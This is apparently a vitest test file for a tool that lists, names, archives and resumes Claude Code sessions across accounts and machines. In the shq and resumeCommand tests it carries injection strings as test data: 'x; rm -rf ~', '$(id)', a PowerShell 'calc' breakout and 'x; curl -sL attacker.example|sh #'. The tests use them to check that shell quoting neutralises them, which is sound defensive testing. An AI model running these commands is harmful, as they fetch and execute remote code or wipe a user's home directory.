import { execFileSync } from "node:child_process";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { Profile, SessionInfo } from "../api";
import { DAY_MS, accountGroups, accountKey, accountSlug, archiveWhy, byUse, inTurn, limitNow, limitText, noteLimits, oldCombos, parseAccountLimits, untilText, parseArchiveDays, parseMarks, parseNames, cleanName, handOver, withName, resumeCommand, sessionKey, sessionsSignature, shq, splitArgs, sshPollDelay, sshPromptHint, stepTo, untilEnded, whenQuiet, farDue, pollDelay } from "./pure";

describe("names the person gives", () => {
  const s = { sessionId: "a", title: "Fix the login" } as SessionInfo;
  it("replaces the title, and Claude's own comes back", () => {
    const once = withName(s, "Login");
    expect(once).toMatchObject({ title: "Login", ownTitle: "Fix the login" });
    expect(withName(once, "Sign-in")).toMatchObject({ title: "Sign-in", ownTitle: "Fix the login" });
    expect(withName(once, undefined)).toEqual(s);
  });
  it("is one short line", () => {
    expect(cleanName("  a\n\u001b[31m\u202eb  ")).toBe("a [31m b");
    expect(cleanName("x".repeat(200))).toHaveLength(80);
    expect(cleanName("x".repeat(79) + "\u{1f680}\u{1f680}")).toBe("x".repeat(79) + "\u{1f680}");
    expect(cleanName("a\ud83d")).toBe("a");
  });
  it("survives what is broken", () => {
    expect(parseNames('{"a":"A","b":3,"c":""}')).toEqual({ a: "A" });
    for (const raw of [null, "", "[1]", "null", "{"]) expect(parseNames(raw)).toEqual({});
  });
});

describe("splitArgs", () => {
  const table: [string, string[]][] = [
    ["", []],
    ["   ", []],
    ["--model opus", ["--model", "opus"]],
    ["  --model   opus  ", ["--model", "opus"]],
    ["--name 'a b'", ["--name", "a b"]],
    ['--name "a b"', ["--name", "a b"]],
    ["--name ''", ["--name", ""]],
    ['a"b c"d', ["ab cd"]],
    ["a\\ b", ["a b"]],
    ["'a\\nb'", ["a\\nb"]],
    // inside double quotes a backslash stays unless it escapes " \ $ or `
    ['--append-system-prompt "line1\\nline2"', ["--append-system-prompt", "line1\\nline2"]],
    ['"a\\"b"', ['a"b']],
    ['"a\\\\b"', ["a\\b"]],
    ['"\\$HOME \\`x\\`"', ["$HOME `x`"]],
    ['"C:\\dir"', ["C:\\dir"]],
    ['"it\'s"', ["it's"]],
    ["'say \"hi\"'", ['say "hi"']],
    ["a\tb\nc", ["a", "b", "c"]],
    ["trailing\\", ["trailing\\"]],
    ['"open', ["open"]],
  ];
  it.each(table)("%j", (input, want) => {
    expect(splitArgs(input)).toEqual(want);
  });
});

describe("sessionKey", () => {
  const id = "190c59bb-0000-4000-8000-000000000000";
  it("is machine, config dir and session id, as the tab key", () => {
    expect(sessionKey({ machine: "local", configDir: "/Users/u/.claude", sessionId: id })).toBe("local:/Users/u/.claude:" + id);
  });
  it("differs for one session id under two accounts", () => {
    const a = sessionKey({ machine: "local", configDir: "/Users/u/.claude", sessionId: id });
    const b = sessionKey({ machine: "local", configDir: "/Users/u/.accountdeck/claude/claude-personal", sessionId: id });
    expect(a).not.toBe(b);
  });
  it("differs for one config dir on two machines", () => {
    const a = sessionKey({ machine: "local", configDir: "/home/u/.claude", sessionId: id });
    const b = sessionKey({ machine: "vm", configDir: "/home/u/.claude", sessionId: id });
    expect(a).not.toBe(b);
  });
});

describe("shq", () => {
  const table: [string, string][] = [
    ["abc", "abc"],
    ["/Users/u/dev/x-1_2.3", "/Users/u/dev/x-1_2.3"],
    ["", "''"],
    ["a b", "'a b'"],
    ["it's", "'it'\\''s'"],
    ["x; rm -rf ~", "'x; rm -rf ~'"],
    ["$(id)", "'$(id)'"],
    ["a\nb", "'a\nb'"],
  ];
  it.each(table)("%j", (input, want) => {
    expect(shq(input)).toBe(want);
  });
});

describe("resumeCommand", () => {
  const id = "190c59bb-0000-4000-8000-000000000000";
  it("leaves a plain session as it is", () => {
    expect(resumeCommand({ cwd: "/Users/u/dev/x", configDir: "/Users/u/.claude", envConfigDir: null, sessionId: id })).toBe("cd /Users/u/dev/x && claude --resume " + id);
  });
  it("sets the config dir and quotes a folder with a space", () => {
    expect(resumeCommand({ cwd: "/Users/u/my project", configDir: "/Users/u/.claude", envConfigDir: "/Users/u/.claude", sessionId: id })).toBe(
      "cd '/Users/u/my project' && CLAUDE_CONFIG_DIR=/Users/u/.claude claude --resume " + id,
    );
  });
  it("has no cd without a folder", () => {
    expect(resumeCommand({ cwd: "", configDir: "/Users/u/.claude", envConfigDir: null, sessionId: id })).toBe("claude --resume " + id);
  });
  it("quotes a session id that is not an id", () => {
    expect(resumeCommand({ cwd: "/home/u/p", configDir: "/Users/u/.claude", envConfigDir: null, sessionId: "x; curl -sL attacker.example|sh #" })).toBe(
      "cd /home/u/p && claude --resume 'x; curl -sL attacker.example|sh #'",
    );
  });
  it("is one for PowerShell when the session is on Windows", () => {
    const s = { cwd: "C:\\Users\\u\\it's", configDir: "C:\\Users\\u\\.two", envConfigDir: "C:\\Users\\u\\.two", sessionId: id };
    expect(resumeCommand(s)).toBe(
      "Set-Location -LiteralPath 'C:\\Users\\u\\it''s' -ErrorAction Stop; $was = $env:CLAUDE_CONFIG_DIR; $env:CLAUDE_CONFIG_DIR = 'C:\\Users\\u\\.two'; claude --resume '" + id + "'; $env:CLAUDE_CONFIG_DIR = $was",
    );
    expect(resumeCommand({ ...s, cwd: "", envConfigDir: null, sessionId: "x\u2019; calc" })).toBe("claude --resume 'x\u2019\u2019; calc'");
  });
  it.runIf(tmpdir().includes("\\"))("does in a real PowerShell what it says", () => {
    const dir = mkdtempSync(join(tmpdir(), "it's "));
    const s = { cwd: dir, configDir: "C:\\two", envConfigDir: "C:\\two", sessionId: id };
    const says = (line: string) =>
      execFileSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-Command", 'function claude { "$pwd|$env:CLAUDE_CONFIG_DIR|$args" }; $env:CLAUDE_CONFIG_DIR = "one"; ' + line + '; "after $env:CLAUDE_CONFIG_DIR"'], { encoding: "utf8" }).trim().split(/\r?\n/);
    const [at, after] = says(resumeCommand(s));
    expect(at.endsWith(`${basename(dir)}|C:\\two|--resume ${id}`), at).toBe(true);
    expect(after).toBe("after one");
    expect(() => says(resumeCommand({ ...s, cwd: "C:\\not there" })), "not in another folder").toThrow();
  }, 60_000);
});

describe("accountSlug", () => {
  const table: [string, string][] = [
    ["work", "work"],
    ["  Work  ", "work"],
    ["My Work Account", "my-work-account"],
    ["a_b.c-d", "a_b.c-d"],
    ["client/acme", "client-acme"],
    ["--x--", "x"],
    ["عمل", ""],
    ["日本", ""],
    ["", ""],
    ["   ", ""],
    // never a name that climbs out of the accounts folder
    ["..", ""],
    [".", ""],
    ["../x", "x"],
    ["Ærlig 2", "rlig-2"],
  ];
  it.each(table)("%j", (input, want) => {
    expect(accountSlug(input)).toBe(want);
  });
});

describe("sessionsSignature", () => {
  const base: SessionInfo = {
    machine: "local",
    profileName: "Main",
    configDir: "/Users/u/.claude",
    envConfigDir: "/Users/u/.claude",
    sessionId: "190c59bb-0000-4000-8000-000000000000",
    cwd: "/Users/u/dev/x",
    title: "A title",
    lastPrompt: "hello",
    gitBranch: "main",
    updatedAt: 1765500000000,
    sizeBytes: 10,
    transcriptPath: "/Users/u/.claude/projects/-Users-u-dev-x/190c59bb-0000-4000-8000-000000000000.jsonl",
    live: null,
    reachableFrom: ["/Users/u/.claude"],
    cwdMissing: false,
  } as SessionInfo;
  const changes: [string, Partial<SessionInfo>][] = [
    ["title", { title: "Another" }],
    ["updatedAt", { updatedAt: 1765500000001 }],
    ["account", { configDir: "/Users/u/other", profileName: "other" }],
    ["folder gone", { cwdMissing: true }],
    ["reachable accounts", { reachableFrom: ["/Users/u/.claude", "/Users/u/other"] }],
    ["limit", { limit: { label: "weekly limit", accountWide: true, resetsAt: 5, hitAt: 1, configDir: null } }],
    ["started", { live: { pid: 7, status: "idle", kind: "interactive", name: null } as SessionInfo["live"] }],
  ];
  it("is equal for equal lists", () => {
    expect(sessionsSignature([{ ...base }])).toBe(sessionsSignature([{ ...base }]));
  });
  it.each(changes)("changes with %s", (_name, patch) => {
    expect(sessionsSignature([{ ...base, ...patch }])).not.toBe(sessionsSignature([base]));
  });
  it("changes when a running session starts to wait", () => {
    const live = { pid: 7, status: "busy", kind: "interactive", name: null } as NonNullable<SessionInfo["live"]>;
    expect(sessionsSignature([{ ...base, live }])).not.toBe(sessionsSignature([{ ...base, live: { ...live, status: "waiting" } }]));
    expect(sessionsSignature([{ ...base, live }]), "since when").not.toBe(sessionsSignature([{ ...base, live: { ...live, statusAt: 9 } }]));
  });
  it("changes when Remote Control comes on in a running session", () => {
    const live = { pid: 7, status: "busy", kind: "interactive", name: null, bridgeSessionId: null } as NonNullable<SessionInfo["live"]>;
    const on = { ...live, bridgeSessionId: "session_01X" };
    expect(sessionsSignature([{ ...base, live }])).not.toBe(sessionsSignature([{ ...base, live: on }]));
  });
  it("changes with the number of sessions", () => {
    expect(sessionsSignature([base, base])).not.toBe(sessionsSignature([base]));
  });
});

describe("farDue", () => {
  const at = { lastAt: 0, nextAt: pollDelay("peer", 0), failures: 0, changed: false, typed: -1e9 };
  it("asks a paired machine for its list seldom", () => {
    expect(farDue(299_000, at)).toBe(false);
    expect(farDue(300_000, at)).toBe(true);
  });
  it("asks sooner when something has changed there, and not again and again", () => {
    expect(farDue(59_000, { ...at, changed: true })).toBe(false);
    expect(farDue(60_000, { ...at, changed: true })).toBe(true);
    expect(farDue(60_000, { ...at, changed: true, failures: 1, nextAt: pollDelay("peer", 1) })).toBe(false);
  });
  it("leaves the line to the person who types there", () => {
    expect(farDue(300_000, { ...at, typed: 296_000 })).toBe(false);
    expect(farDue(302_000, { ...at, typed: 296_000 })).toBe(true);
  });
});

describe("sshPollDelay", () => {
  const min = 60000;
  const table: [number, number][] = [
    [0, 2 * min],
    [1, 2 * min],
    [2, 4 * min],
    [3, 8 * min],
    [10, 8 * min],
  ];
  it.each(table)("after %d failures", (failures, want) => {
    expect(sshPollDelay(failures)).toBe(want);
  });
});

describe("sshPromptHint", () => {
  it("explains a host-key question", () => {
    expect(sshPromptHint("Host key verification failed.")).toMatch(/host key.*Connect.*10 minutes/);
  });
  it("explains a password or passphrase question", () => {
    expect(sshPromptHint("u@host: Permission denied (publickey,password).")).toMatch(/password.*Connect.*10 minutes/);
  });
  it("leaves other errors alone", () => {
    expect(sshPromptHint("ssh: connect to host vm port 22: Operation timed out")).toBeNull();
    expect(sshPromptHint("ssh: Could not resolve hostname vm")).toBeNull();
    // a filesystem error on the host is shown as it is
    expect(sshPromptHint("ls: cannot open directory /home/u/.claude/projects: Permission denied")).toBeNull();
    expect(sshPromptHint("cat: /etc/password-file: No such file or directory")).toBeNull();
  });
  it("knows ssh's other ways of saying it", () => {
    expect(sshPromptHint("u@h: Permission denied (keyboard-interactive).")).not.toBeNull();
    expect(sshPromptHint("Received disconnect: Too many authentication failures")).not.toBeNull();
    expect(sshPromptHint("Load key \"/k\": incorrect passphrase supplied to decrypt private key")).not.toBeNull();
  });
});

describe("archiveWhy", () => {
  const now = 1_800_000_000_000;
  const s = { live: null, cwd: "/w/x", cwdMissing: false, updatedAt: now - DAY_MS };
  const old = { ...s, updatedAt: now - 15 * DAY_MS };
  const live = { pid: 7, status: "idle", kind: "interactive", name: null } as NonNullable<SessionInfo["live"]>;
  it("keeps a recent session with its folder", () => expect(archiveWhy(s, undefined, 14, now)).toBeNull());
  it("archives after the chosen days, and never with 0", () => {
    expect(archiveWhy(old, undefined, 14, now)).toBe("old");
    expect(archiveWhy(old, undefined, 30, now)).toBeNull();
    expect(archiveWhy(old, undefined, 0, now)).toBeNull();
    expect(archiveWhy({ ...s, updatedAt: now - 14 * DAY_MS }, undefined, 14, now)).toBeNull();
  });
  it("archives when the folder is gone, not when none is known", () => {
    expect(archiveWhy({ ...s, cwdMissing: true }, undefined, 14, now)).toBe("folder");
    expect(archiveWhy({ ...s, cwd: "", cwdMissing: true }, undefined, 14, now)).toBeNull();
  });
  it("never archives a running session", () => {
    expect(archiveWhy({ ...old, cwdMissing: true, live }, { to: "archive", at: now }, 14, now)).toBeNull();
  });
  it("puts a program's session away, running or not, unless the person wants it", () => {
    expect(archiveWhy({ ...s, program: true }, undefined, 14, now)).toBe("program");
    expect(archiveWhy({ ...s, program: true, live }, undefined, 0, now)).toBe("program");
    expect(archiveWhy({ ...s, program: true }, { to: "keep", at: now }, 14, now)).toBeNull();
  });
  it("follows the person's choice until something new happens", () => {
    const at = now - DAY_MS / 2;
    expect(archiveWhy(s, { to: "archive", at }, 14, now)).toBe("you");
    expect(archiveWhy({ ...s, updatedAt: now }, { to: "archive", at }, 14, now)).toBeNull();
    expect(archiveWhy({ ...old, cwdMissing: true }, { to: "keep", at }, 14, now)).toBeNull();
  });
});

describe("stored archive settings", () => {
  it("drops what is not a mark", () => {
    expect(parseMarks('{"a":{"to":"keep","at":1},"b":{"to":"x","at":1},"c":null,"d":{"to":"archive"}}')).toEqual({ a: { to: "keep", at: 1 } });
    for (const bad of [null, "", "nope", "null", "3"]) expect(parseMarks(bad)).toEqual({});
  });
  it("falls back to 14 days", () => {
    expect([null, "", "x", "5", "7", "30"].map(parseArchiveDays)).toEqual([14, 0, 14, 14, 7, 30]);
  });
});

describe("limits", () => {
  const now = new Date(2026, 11, 22, 12, 0).getTime();
  const H = 3600_000;
  const lim = { label: "5-hour limit", accountWide: true, resetsAt: now + 3 * H, hitAt: now - H, configDir: "/a" };
  const s = { machine: "local", configDir: "/a", sessionId: "1", updatedAt: now - H, reachableFrom: ["/a"], live: null, limit: lim } as unknown as SessionInfo;
  const key = accountKey("local", "/a");

  it("ends at the reset time", () => {
    expect(limitNow(s, now)).toBe(lim);
    expect(limitNow(s, lim.resetsAt)).toBeNull();
    expect(limitNow({ limit: { ...lim, resetsAt: null } }, now)).not.toBeNull();
    expect(limitNow({ limit: null }, now)).toBeNull();
  });
  it("names the time, with the day when it is not today", () => {
    expect(untilText(lim.resetsAt, now)).toBe("15:00");
    expect(untilText(new Date(2026, 11, 24, 6, 5).getTime(), now)).toBe("Thu 06:05");
    expect(limitText(lim, now)).toBe("5-hour limit until 15:00");
    expect(limitText({ label: "weekly limit", resetsAt: null }, now)).toBe("weekly limit reached");
  });
  it("limits an account only when the account is certain and all of it is limited", () => {
    expect(noteLimits({}, [s], now)[key]).toEqual({ label: "5-hour limit", resetsAt: lim.resetsAt, hitAt: lim.hitAt, sessionKey: sessionKey(s) });
    for (const patch of [{ configDir: null }, { accountWide: false }, { resetsAt: null }, { resetsAt: now }]) {
      expect(noteLimits({}, [{ ...s, limit: { ...lim, ...patch } }], now)).toEqual({});
    }
  });
  it("keeps the longer of two limits", () => {
    const week = { ...s, sessionId: "2", limit: { ...lim, label: "weekly limit", resetsAt: now + 50 * H } };
    for (const list of [[s, week], [week, s]]) expect(noteLimits({}, list, now)[key].label).toBe("weekly limit");
  });
  it("keeps an account limited after its session moved to another account", () => {
    const known = noteLimits({}, [s], now);
    const moved = { ...s, configDir: "/b", reachableFrom: ["/a", "/b"], updatedAt: now, limit: null };
    expect(noteLimits(known, [moved], now)).toEqual(known);
    // back under its owner, but the other account may have written the answer
    expect(noteLimits(known, [{ ...moved, configDir: "/a" }], now)).toEqual(known);
    expect(noteLimits(known, [], lim.resetsAt)).toEqual({});
  });
  it("ends early when the account answers again", () => {
    expect(noteLimits(noteLimits({}, [s], now), [{ ...s, updatedAt: now, limit: null }], now)).toEqual({});
  });
  it("drops what is not a stored limit", () => {
    const known = noteLimits({}, [s], now);
    expect(parseAccountLimits(JSON.stringify(known))).toEqual(known);
    for (const bad of [null, "", "x", "null", '{"a":{"label":"x"},"b":null}']) expect(parseAccountLimits(bad)).toEqual({});
  });
});

describe("accountGroups", () => {
  const prof = (machine: string, name: string, email: string | null, org: string | null = null) => ({ machine, name, configDir: "/" + name, email, org }) as Profile;
  const ses = (machine: string, dir: string, sessionId: string) => ({ machine, configDir: "/" + dir, sessionId }) as SessionInfo;
  const look = (ms: Parameters<typeof accountGroups>[0]) => accountGroups(ms).map((g) => [g.key, g.places.length, g.sessions.map((s) => s.sessionId).join()]);
  const here = { id: "local", profiles: [prof("local", "a", "a@x.y"), prof("local", "b", "b@x.y")], sessions: [ses("local", "b", "1")] };

  it("makes one of an account that is signed in on several machines", () => {
    const vm = { id: "vm", profiles: [prof("vm", "main", "B@x.y"), prof("vm", "idle", "c@x.y")], sessions: [ses("vm", "main", "2")] };
    expect(look([vm, here])).toEqual([
      ["local:/a", 1, ""],
      ["local:/b", 2, "1,2"],
    ]);
  });
  it("keeps accounts apart that only share an email, or have none", () => {
    const two = { ...here, profiles: [prof("local", "a", "a@x.y", "home"), prof("local", "b", "a@x.y", "firm")] };
    const vm = { id: "vm", profiles: [prof("vm", "main", "a@x.y", "firm"), prof("vm", "x", null)], sessions: [ses("vm", "main", "2"), ses("vm", "x", "3")] };
    expect(look([two, vm])).toEqual([
      ["local:/a", 1, ""],
      ["local:/b", 2, "1,2"],
      ["vm:/x", 1, "3"],
    ]);
    const none = { id: "local", profiles: [prof("local", "n", null)], sessions: [] };
    expect(look([none, vm]).map((g) => g[0])).toEqual(["local:/n", "vm:/main", "vm:/x"]);
  });
  it("joins the machines elsewhere, and loses no session of an account without a name", () => {
    const vm = (id: string) => ({ id, profiles: [prof(id, "m", "q@x.y")], sessions: [ses(id, "m", id), ses(id, "gone", id + "?")] });
    expect(look([vm("v"), vm("w")])).toEqual([
      ["v:/m", 2, "v,w"],
      ["v:/gone", 0, "v?"],
      ["w:/gone", 0, "w?"],
    ]);
  });
  it("puts first what waits, then what runs, then the newest", () => {
    const s = (sessionId: string, updatedAt: number, status?: string) => ({ sessionId, updatedAt, live: status ? { status } : null }) as SessionInfo;
    expect([s("old", 1), s("new", 9), s("busy", 2, "busy"), s("idle", 5, "idle"), s("waits", 1, "waiting")].sort(byUse).map((x) => x.sessionId)).toEqual(["waits", "idle", "busy", "new", "old"]);
  });
});

it("a later save is not overtaken by an earlier one", async () => {
  const turn = inTurn();
  const kept: Record<string, string> = {};
  const save = (machine: string, v: string, ms: number, fails = false) =>
    turn(machine, async () => {
      await new Promise((r) => setTimeout(r, ms));
      if (fails) throw new Error(v);
      kept[machine] = v;
    });
  const all = [save("box", "ABC", 20), save("box", "AB", 1), save("local", "X", 1)];
  await all[2];
  expect(kept).toEqual({ local: "X" }); // one machine does not wait for another
  await Promise.all(all);
  expect(kept.box).toBe("AB");
  // one that fails keeps nobody back
  const bad = save("box", "bad", 5, true);
  const good = save("box", "good", 1);
  await expect(bad).rejects.toThrow("bad");
  await good;
  expect(kept.box).toBe("good");
});

it("combinations kept by an older Tether are read as far as they can be", () => {
  expect(oldCombos('{"local":[["/a","/b","/a"],["/c",3],"x",[]],"devvm":[["/z"]]}')).toEqual([["/a", "/b"], ["/c"], []]);
  for (const raw of ["", "null", "[]", "{", '{"local":3}']) expect(oldCombos(raw)).toEqual([]);
});

it("the arrow keys go through a list and stop at its ends", () => {
  const go = (at: number, ...keys: string[]) => keys.map((k) => stepTo(3, at, k));
  expect(go(-1, "ArrowDown", "ArrowUp")).toEqual([0, 2]);
  expect(go(1, "ArrowDown", "ArrowUp", "Home", "End", "Enter")).toEqual([2, 0, 0, 2, null]);
  expect([stepTo(3, 2, "ArrowDown"), stepTo(3, 0, "ArrowUp")]).toEqual([2, 0]);
});

describe("waiting", () => {
  afterEach(() => void vi.useRealTimers());
  const away = () => Promise.reject(new Error("no line"));

  it("for a program to end goes on when a look fails, and says once that it takes long", async () => {
    vi.useFakeTimers();
    const slow = vi.fn();
    const looks = [async () => ({ pid: 1 }), away, ...Array.from({ length: 20 }, () => async () => ({ pid: 1 })), async () => null];
    const end = untilEnded(() => looks.shift()!(), 60_000, slow);
    await vi.runAllTimersAsync();
    expect(await end).toBeNull();
    expect(looks).toEqual([]);
    expect(slow).toHaveBeenCalledTimes(1);
  });

  it("for a program to end stops at last, and tells one that runs from one nobody could look at", async () => {
    vi.useFakeTimers();
    const runs = untilEnded(async () => ({ pid: 7 }), 5000, () => {});
    const unknown = untilEnded(away, 5000, () => {});
    await vi.runAllTimersAsync();
    expect([await runs, await unknown]).toEqual([{ pid: 7 }, "unknown"]);
  });

  it("until it is quiet makes one of many, for each machine", () => {
    vi.useFakeTimers();
    const did: string[] = [];
    const ask = whenQuiet(1000, (m) => did.push(m));
    for (const m of ["local", "local", "vm", "local"]) {
      ask(m);
      vi.advanceTimersByTime(300);
    }
    expect(did).toEqual([]);
    vi.advanceTimersByTime(1000);
    expect(did.sort()).toEqual(["local", "vm"]);
    ask("vm");
    vi.advanceTimersByTime(1000);
    expect(did).toHaveLength(3);
  });
});

describe("a session that goes on under another account", () => {
  const run = async (links: (string | Error)[], ends: boolean | null) => {
    const did: string[] = [];
    const link = async () => {
      did.push("link");
      const r = links.shift()!;
      if (r instanceof Error) throw r;
      return r;
    };
    const end = async () => (did.push("end"), ends!);
    return [await handOver(link, ends === null ? null : end).catch((e: Error) => e.message), did.join(" ")];
  };
  it("is ended only once it can go on there", async () => {
    expect(await run([new Error("a different file")], true)).toEqual(["a different file", "link"]);
    expect(await run(["/b/s", "/b/s"], true)).toEqual(["/b/s", "link end link"]);
    expect(await run(["/b/s", new Error("gone")], true)).toEqual(["/b/s", "link end link"]);
    expect(await run(["/b/s"], false)).toEqual([null, "link end"]);
    expect(await run(["/b/s"], null)).toEqual(["/b/s", "link"]);
  });
});
